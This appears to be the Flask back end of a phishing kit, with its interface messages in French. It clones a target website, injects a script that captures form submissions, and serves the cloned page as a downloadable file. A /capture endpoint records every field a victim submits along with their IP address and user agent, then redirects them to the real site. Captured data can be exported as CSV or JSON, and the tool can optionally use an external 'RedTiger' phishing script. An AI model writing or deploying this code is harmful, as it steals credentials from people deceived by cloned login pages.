"""Web front end for cloning websites into downloadable standalone HTML kits.

Run: python app.py   (then open http://127.0.0.1:5000)
"""

from __future__ import annotations

import json
import os
import re
import secrets
import threading
from datetime import datetime, timezone
from io import BytesIO
from pathlib import Path

from werkzeug.middleware.proxy_fix import ProxyFix
from flask import (
    Flask,
    Response,
    abort,
    jsonify,
    redirect,
    render_template,
    request,
    send_file,
)

from capture import CaptureStore, inject_capture
from cloner import (
    DEFAULT_UA,
    clone_native,
    clone_redtiger,
    normalize_url,
    safe_filename,
)

BASE_DIR = Path(__file__).resolve().parent
DATA_DIR = BASE_DIR / "data"
CLONES_DIR = DATA_DIR / "clones"
JOBS_FILE = DATA_DIR / "jobs.json"
SLUG_RE = re.compile(r"^[a-f0-9]{10}$")
MAX_CAPTURE_BYTES = 65536
MAX_JOBS = 50

DEFAULT_REDTIGER_DIR = Path(
    os.environ.get(
        "REDTIGER_DIR",
        r"C:\Users\skutt\Desktop\RedTiger-Tools-main",
    )
)

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 2 * 1024 * 1024
# Behind Render/Nginx/Caddy: trust forwarded proto/host for absolute capture URLs.
if os.environ.get("PHISH_BEHIND_PROXY"):
    app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1, x_port=1)

CLONES_DIR.mkdir(parents=True, exist_ok=True)
store = CaptureStore()
_jobs_lock = threading.Lock()


def _load_jobs() -> list[dict]:
    with _jobs_lock:
        try:
            return json.loads(JOBS_FILE.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            return []


def _save_jobs(jobs: list[dict]) -> None:
    with _jobs_lock:
        tmp = JOBS_FILE.with_suffix(".tmp")
        tmp.write_text(json.dumps(jobs[-MAX_JOBS:], ensure_ascii=False, indent=2), encoding="utf-8")
        tmp.replace(JOBS_FILE)


def _job_for(slug: str) -> dict | None:
    if not SLUG_RE.match(slug):
        return None
    for job in reversed(_load_jobs()):
        if job.get("slug") == slug:
            return job
    return None


def _capture_base() -> str:
    override = (request.get_json(silent=True) or {}).get("capture_base") if request.is_json else None
    if isinstance(override, str) and override.strip():
        return normalize_url(override.strip()).rstrip("/")
    public = os.environ.get("PHISH_PUBLIC_BASE", "").strip()
    if public:
        return normalize_url(public).rstrip("/")
    return request.host_url.rstrip("/")


def _flatten_form(form) -> dict:
    result: dict = {}
    for key in form.keys():
        values = form.getlist(key)
        result[key] = values[0] if len(values) == 1 else values
    return result


@app.get("/")
def index():
    redtiger_ok = (DEFAULT_REDTIGER_DIR / "Program" / "Phishing-Attack.py").is_file()
    return render_template(
        "index.html",
        capture_base=_capture_base(),
        redtiger_available=redtiger_ok,
        default_ua=DEFAULT_UA,
    )


@app.get("/api/health")
def health():
    return jsonify(
        {
            "ok": True,
            "engines": {
                "native": True,
                "redtiger": (DEFAULT_REDTIGER_DIR / "Program" / "Phishing-Attack.py").is_file(),
            },
            "capture_base": _capture_base(),
            "jobs": len(_load_jobs()),
            "captures": len(store.list(limit=MAX_JOBS)),
        }
    )


@app.post("/api/clone")
def api_clone():
    body = request.get_json(silent=True)
    if not isinstance(body, dict):
        return jsonify({"error": "Corps JSON invalide."}), 400

    raw_url = body.get("url", "")
    try:
        target = normalize_url(raw_url)
    except ValueError as exc:
        return jsonify({"error": str(exc)}), 400

    engine = str(body.get("engine", "native")).lower()
    if engine not in ("native", "redtiger"):
        return jsonify({"error": "Moteur inconnu : native ou redtiger."}), 400
    if engine == "redtiger" and not (DEFAULT_REDTIGER_DIR / "Program" / "Phishing-Attack.py").is_file():
        return jsonify({"error": "Script RedTiger introuvable (REDTIGER_DIR).", "engine": engine}), 400

    capture_enabled = bool(body.get("capture", True))
    user_agent = body.get("user_agent") if isinstance(body.get("user_agent"), str) else None

    try:
        result = clone_native(target, user_agent) if engine == "native" else clone_redtiger(target, DEFAULT_REDTIGER_DIR)
    except Exception as exc:
        return jsonify({"error": f"Copie impossible : {exc}", "engine": engine}), 502

    raw_redirect = body.get("redirect_url")
    if isinstance(raw_redirect, str) and raw_redirect.strip():
        try:
            redirect_url = normalize_url(raw_redirect.strip())
        except ValueError as exc:
            return jsonify({"error": f"URL de redirection invalide : {exc}"}), 400
    else:
        redirect_url = result.final_url or target

    try:
        base = _capture_base()
    except ValueError as exc:
        return jsonify({"error": f"URL de capture invalide : {exc}"}), 400

    slug = secrets.token_hex(5)
    while (CLONES_DIR / f"{slug}.html").exists():
        slug = secrets.token_hex(5)

    html = result.html
    capture_endpoint = f"{base}/capture/{slug}"
    if capture_enabled:
        html = inject_capture(html, slug, capture_endpoint, redirect_url, result.final_url)

    filename = safe_filename(result.title, "Phishing") + ".html"
    clone_path = CLONES_DIR / f"{slug}.html"
    clone_path.write_text(html, encoding="utf-8")

    job = {
        "slug": slug,
        "filename": filename,
        "title": result.title,
        "target_url": result.target_url,
        "final_url": result.final_url,
        "redirect_url": redirect_url,
        "capture_enabled": capture_enabled,
        "capture_endpoint": capture_endpoint,
        "engine": result.engine,
        "stats": result.stats,
        "size": clone_path.stat().st_size,
        "created_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
    }
    _save_jobs(_load_jobs() + [job])

    return jsonify(
        {
            **job,
            "download_url": f"/download/{slug}",
            "preview_url": f"/preview/{slug}",
            "captures_url": f"/api/captures?slug={slug}",
        }
    ), 201


@app.get("/download/<slug>")
def download(slug: str):
    job = _job_for(slug)
    if job is None:
        abort(404)
    path = CLONES_DIR / f"{slug}.html"
    if not path.is_file():
        abort(404)
    return send_file(path, as_attachment=True, download_name=job["filename"], mimetype="text/html")


@app.get("/preview/<slug>")
def preview(slug: str):
    job = _job_for(slug)
    if job is None:
        abort(404)
    path = CLONES_DIR / f"{slug}.html"
    if not path.is_file():
        abort(404)
    return Response(path.read_text(encoding="utf-8"), mimetype="text/html")


@app.get("/api/jobs")
def api_jobs():
    return jsonify({"jobs": list(reversed(_load_jobs()))})


@app.post("/capture/<slug>")
def capture(slug: str):
    if request.content_length and request.content_length > MAX_CAPTURE_BYTES:
        return jsonify({"error": "Payload trop volumineux."}), 413

    job = _job_for(slug)
    raw = request.get_data(cache=True)
    if len(raw) > MAX_CAPTURE_BYTES:
        return jsonify({"error": "Payload trop volumineux."}), 413

    if request.is_json:
        payload = request.get_json(silent=True)
        if not isinstance(payload, dict):
            return jsonify({"error": "JSON invalide."}), 400
        fields = payload.get("fields") if isinstance(payload.get("fields"), dict) else payload
        source = str(payload.get("source", ""))[:2048]
        redirect_to = str(payload.get("redirect", ""))[:2048]
    else:
        form = _flatten_form(request.form)
        source = str(form.pop("__phish_source", ""))[:2048]
        redirect_to = str(form.pop("__phish_redirect", ""))[:2048]
        form.pop("__phish_slug", None)
        form.pop("__phish_redirect", None)
        fields = form

    clean = {}
    for key, value in fields.items():
        if key in ("__phish_slug", "__phish_redirect", "__phish_source"):
            continue
        clean[key] = value

    target_url = job["final_url"] if job else ""
    if not redirect_to:
        redirect_to = job["redirect_url"] if job and job.get("redirect_url") else target_url or "/"
    if not redirect_to.startswith(("http://", "https://")) and not redirect_to.startswith("/"):
        redirect_to = "/"

    forwarded = request.headers.get("X-Forwarded-For", "")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.remote_addr or "")

    store.append(
        {
            "id": secrets.token_hex(4),
            "slug": slug,
            "target_url": target_url,
            "source": source,
            "ip": ip,
            "user_agent": request.headers.get("User-Agent", ""),
            "fields": clean,
        }
    )

    is_beacon = (
        request.headers.get("X-Phish-Beacon") == "1"
        or request.headers.get("Sec-Fetch-Dest") == "empty"
        or request.method == "POST" and request.is_json
    )
    if is_beacon:
        return Response(status=204)
    return redirect(redirect_to, code=302)


@app.get("/api/captures")
def api_captures():
    slug = request.args.get("slug") or None
    try:
        limit = int(request.args.get("limit", "500"))
    except ValueError:
        limit = 500
    return jsonify({"captures": store.list(slug=slug, limit=limit)})


@app.get("/api/captures/export")
def api_captures_export():
    slug = request.args.get("slug") or None
    fmt = request.args.get("format", "json").lower()
    rows = store.list(slug=slug, limit=2000)
    if fmt == "csv":
        content = store.export_csv(rows).encode("utf-8")
        return send_file(
            BytesIO(content),
            as_attachment=True,
            download_name="captures.csv",
            mimetype="text/csv; charset=utf-8",
        )
    content = json.dumps(rows, ensure_ascii=False, indent=2).encode("utf-8")
    return send_file(
        BytesIO(content),
        as_attachment=True,
        download_name="captures.json",
        mimetype="application/json",
    )


@app.errorhandler(404)
def not_found(_error):
    if request.path.startswith("/api/"):
        return jsonify({"error": "Introuvable."}), 404
    return "404 — Introuvable", 404


@app.errorhandler(413)
def too_large(_error):
    return jsonify({"error": "Requete trop volumineuse."}), 413


if __name__ == "__main__":
    host = os.environ.get("PHISH_HOST", "127.0.0.1")
    port = int(os.environ.get("PORT") or os.environ.get("PHISH_PORT", "5000"))
    app.run(host=host, port=port, threaded=True, debug=False)
